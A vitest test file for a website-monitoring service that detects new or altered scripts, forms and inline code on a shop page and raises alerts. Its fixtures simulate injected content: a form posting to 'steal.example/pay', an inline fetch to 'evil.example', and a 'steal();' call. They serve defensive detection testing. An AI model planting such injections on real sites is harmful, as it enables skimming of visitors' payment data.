import { beforeEach, describe, expect, it, vi } from 'vitest';
import { createTestD1 } from '../../test/d1.js';
import { FakeHTMLRewriter } from '../../test/htmlrewriter.js';
import { renderAlert } from './alerts/messages.js';
import { REQUESTS } from './checks/resources.js';
import { LEARN_SCANS, listResources, reviewResources, runResourcesJob } from './resources.js';
import { listScriptDomains, reviewScriptDomain } from './scripts.js';
import { getSite } from './sites.js';

const DAY = 864e5;
const t0 = Date.UTC(2026, 0, 1);
/** @type {any} */
let db;
let siteId;
let html;
let status;

const OWN = '<script src="/app.js?v=1"></script>';
const CDN = '<script src="https://cdn.example/lib.js"></script>';

beforeEach(() => {
  db = createTestD1();
  siteId = Number(db.raw.prepare("INSERT INTO sites (name, url, created_at, updated_at) VALUES ('Shop', 'https://www.shop.example/', 0, 0)").run().lastInsertRowid);
  db.raw.prepare('INSERT INTO site_state (site_id, updated_at, scripts_scanned_at) VALUES (?, 0, 1)').run(siteId);
  for (const d of ['www.shop.example', 'cdn.example']) db.raw.prepare("INSERT INTO script_baseline (site_id, domain, status, first_seen, last_seen) VALUES (?, ?, 'approved', 0, 0)").run(siteId, d);
  html = OWN + CDN;
  status = 200;
  vi.stubGlobal('HTMLRewriter', FakeHTMLRewriter);
  vi.stubGlobal('fetch', vi.fn(async () => new Response(html, { status, headers: { 'content-type': 'text/html' } })));
});

const scan = (day) => runResourcesJob({ DB: db }, t0 + day * DAY, 40);
const pending = async () => (await listResources(db, siteId)).filter((r) => r.status === 'pending');
const approveAll = async (day) => reviewResources(db, siteId, (await pending()).map(({ kind, key }) => ({ kind: String(kind), key: String(key) })), 'approve', t0 + day * DAY);
const open = () => db.raw.prepare('SELECT kind, subject, severity FROM security_incidents WHERE closed_at IS NULL').all();

describe('runResourcesJob', () => {
  it('approves the first scan silently and stays quiet about nonces and versions', async () => {
    const page = (n) => `<script src="/app.js?v=${n}" nonce="n${n}"></script><script nonce="n${n}">start({"nonce":"x${n}","t":${n}00})</script><link rel="stylesheet" href="/s.${n}f2a9c1b.css">`;
    for (let day = 0; day < 10; day++) {
      html = page(day);
      expect((await scan(day)).alerts, `day ${day}`).toEqual([]);
    }
    expect((await listResources(db, siteId)).map((r) => r.status)).toEqual(['approved', 'approved', 'approved']);
  });

  it('alerts once for a new script on a known domain and never again after approval', async () => {
    await scan(0);
    html += '<script src="https://cdn.example/extra.js?v=1"></script>';
    const { alerts } = await scan(1);
    expect(alerts).toMatchObject([{ dedupKey: `page_changed:${siteId}:${t0 + DAY}`, type: 'page_changed', payload: { items: [{ kind: 'script', label: 'https://cdn.example/extra.js?v=1', changed: false, new_host: false }], more: 0 } }]);
    expect((await scan(2)).alerts).toEqual([]);
    expect(open()).toEqual([{ kind: 'page_resource', subject: 'script cdn.example/extra.js', severity: 'high' }]);
    expect((await getSite(db, siteId)).scripts_pending).toBe(1);

    expect(await approveAll(2)).toBe(1);
    expect(open()).toEqual([]);
    expect((await getSite(db, siteId)).scripts_pending).toBe(0);
    expect((await scan(3)).alerts).toEqual([]);
    // Gone for a while and back: still approved.
    html = OWN;
    for (const day of [4, 5, 6]) expect((await scan(day)).alerts).toEqual([]);
    html = `${OWN}<script src="https://cdn.example/extra.js?v=7"></script>`;
    expect((await scan(7)).alerts).toEqual([]);
  });

  it('says when an unapproved script is gone, after two scans without it', async () => {
    await scan(0);
    html += '<script src="/x.js"></script>';
    await scan(1);
    html = OWN + CDN;
    expect((await scan(2)).alerts).toEqual([]);
    expect((await scan(3)).alerts).toMatchObject([{ type: 'resolved', payload: { items: [{ kind: 'page_resource', subject: 'script www.shop.example/x.js' }] } }]);
    expect(open()).toEqual([]);
    expect((await scan(4)).alerts).toEqual([]);
  });

  it('asks about any item from an unknown domain, but not about new ones from a known domain', async () => {
    await scan(0);
    html += '<link rel="stylesheet" href="/new.css"><link rel="stylesheet" href="https://img.shop.example/a.css"><form action="https://steal.example/pay"></form>';
    const { alerts } = await scan(1);
    expect(alerts).toHaveLength(1);
    expect(alerts[0].payload).toMatchObject({ items: [{ kind: 'form', new_host: true }], more: 0 });
    expect(open()).toEqual([{ kind: 'page_resource', subject: 'form steal.example', severity: 'critical' }]);
    await approveAll(1);
    html += '<link rel="stylesheet" href="https://steal.example/b.css">';
    expect((await scan(2)).alerts).toEqual([]);
  });

  it('reports a new script domain as the domain check does, in one message', async () => {
    await scan(0);
    html += '<script src="https://new.example/a.js"></script><script src="https://new.example/b.js"></script>';
    expect((await scan(1)).alerts).toMatchObject([{ type: 'new_script', payload: { domain: 'new.example' } }]);
    expect(open()).toEqual([{ kind: 'script_domain', subject: 'new.example', severity: 'critical' }]);
    expect((await scan(2)).alerts).toEqual([]);
    expect(await pending()).toHaveLength(2);
    expect((await getSite(db, siteId)).scripts_pending).toBe(1);

    await reviewScriptDomain(db, siteId, 'new.example', 'approve', t0 + 2 * DAY);
    expect(await pending()).toEqual([]);
    expect(open()).toEqual([]);
    expect((await scan(3)).alerts).toEqual([]);
  });

  it('forgets the scripts of a domain that is removed', async () => {
    await scan(0);
    html += '<script src="https://new.example/a.js"></script>';
    await scan(1);
    await reviewScriptDomain(db, siteId, 'new.example', 'remove', t0 + DAY);
    expect(await pending()).toEqual([]);
    expect((await listScriptDomains(db, siteId)).map((d) => d.domain)).not.toContain('new.example');
  });

  it('changes nothing when the page cannot be read', async () => {
    await scan(0);
    html += '<script src="/x.js"></script>';
    await scan(1);
    status = 503;
    for (const day of [2, 3, 4]) expect((await scan(day)).alerts).toEqual([]);
    expect(open()).toHaveLength(1);
  });

  it('does not take a failed first scan as the baseline', async () => {
    status = 503;
    await scan(0);
    status = 200;
    expect((await scan(1)).alerts).toEqual([]);
    expect(await pending()).toEqual([]);
  });

  it('runs once a day, after the first domain check and with enough budget', async () => {
    expect(await runResourcesJob({ DB: db }, t0, REQUESTS - 1)).toEqual({ requests: 0, alerts: [] });
    db.raw.exec('UPDATE site_state SET scripts_scanned_at = NULL');
    expect((await scan(0)).requests).toBe(0);
    db.raw.exec('UPDATE site_state SET scripts_scanned_at = 1');
    expect((await scan(0)).requests).toBe(1);
    expect((await scan(0.5)).requests).toBe(0);
  });
});

describe('inline scripts', () => {
  // The same first 60 characters make these versions of one script.
  const START = 'window.applicationSettings = window.applicationSettings || defaults();';
  const inline = (code) => `${OWN}<script>${START}${code}</script>`;
  const learn = async (code) => {
    html = inline(code);
    for (let day = 0; day < LEARN_SCANS; day++) expect((await scan(day)).alerts).toEqual([]);
    return LEARN_SCANS;
  };

  it('alerts for a new one, naming its place and the addresses in it', async () => {
    html = OWN;
    await scan(0);
    html += '<script>fetch("https://evil.example/c")</script>';
    const { alerts } = await scan(1);
    expect(alerts[0].payload).toMatchObject({ items: [{ kind: 'inline_script', position: 2, hosts: 'evil.example', changed: false }] });
    expect(renderAlert('page_changed', { site_name: 'Shop', ...alerts[0].payload }, 'tr').text).toMatch(/Satır içi script: #[0-9a-f]{8} \(sayfadaki 2\. script, geçen adresler: evil\.example\)/);
  });

  it('alerts when learned code changes, and resolves when it is back', async () => {
    const day = await learn('a();');
    html = inline('a();steal();');
    expect((await scan(day)).alerts[0].payload).toMatchObject({ items: [{ changed: true }] });
    expect((await listResources(db, siteId))[0]).toMatchObject({ status: 'pending', changed: true });
    expect((await scan(day + 1)).alerts).toEqual([]);
    html = inline('a();');
    expect((await scan(day + 2)).alerts).toMatchObject([{ type: 'resolved', payload: { items: [{ kind: 'page_resource' }] } }]);
    expect(open()).toEqual([]);
  });

  it('stays approved when it changed, left the page and came back as it was', async () => {
    const day = await learn('a();');
    html = inline('b();');
    await scan(day);
    html = OWN;
    await scan(day + 1);
    expect((await scan(day + 2)).alerts).toMatchObject([{ type: 'resolved' }]);
    html = inline('a();');
    expect((await scan(day + 3)).alerts).toEqual([]);
  });

  it('gives up on one that changes on every scan, until it is watched again', async () => {
    for (let day = 0; day < 12; day++) {
      html = inline(`${'f();'.repeat(day + 1)}`);
      expect((await scan(day)).alerts).toEqual([]);
    }
    const [item] = (await listResources(db, siteId)).filter((r) => r.kind === 'inline_script');
    expect(item.status).toBe('ignored');
    const ref = [{ kind: 'inline_script', key: String(item.key) }];
    expect(await reviewResources(db, siteId, ref, 'approve', 1)).toBe(0);
    expect(await reviewResources(db, siteId, ref, 'watch', 1)).toBe(1);
    expect(await reviewResources(db, siteId, ref, 'ignore', 1)).toBe(1);
  });

  it('only approves what was named, on that site', async () => {
    await scan(0);
    html += '<script src="/x.js"></script><script src="/y.js"></script>';
    await scan(1);
    const x = [{ kind: 'script', key: 'www.shop.example/x.js' }];
    expect(await reviewResources(db, siteId + 1, x, 'approve', 1)).toBe(0);
    expect(await reviewResources(db, siteId, x, 'approve', 1)).toBe(1);
    expect(open().map((i) => i.subject)).toEqual(['script www.shop.example/y.js']);
    expect(await reviewResources(db, siteId, x, 'ignore', 1)).toBe(0);
  });
});
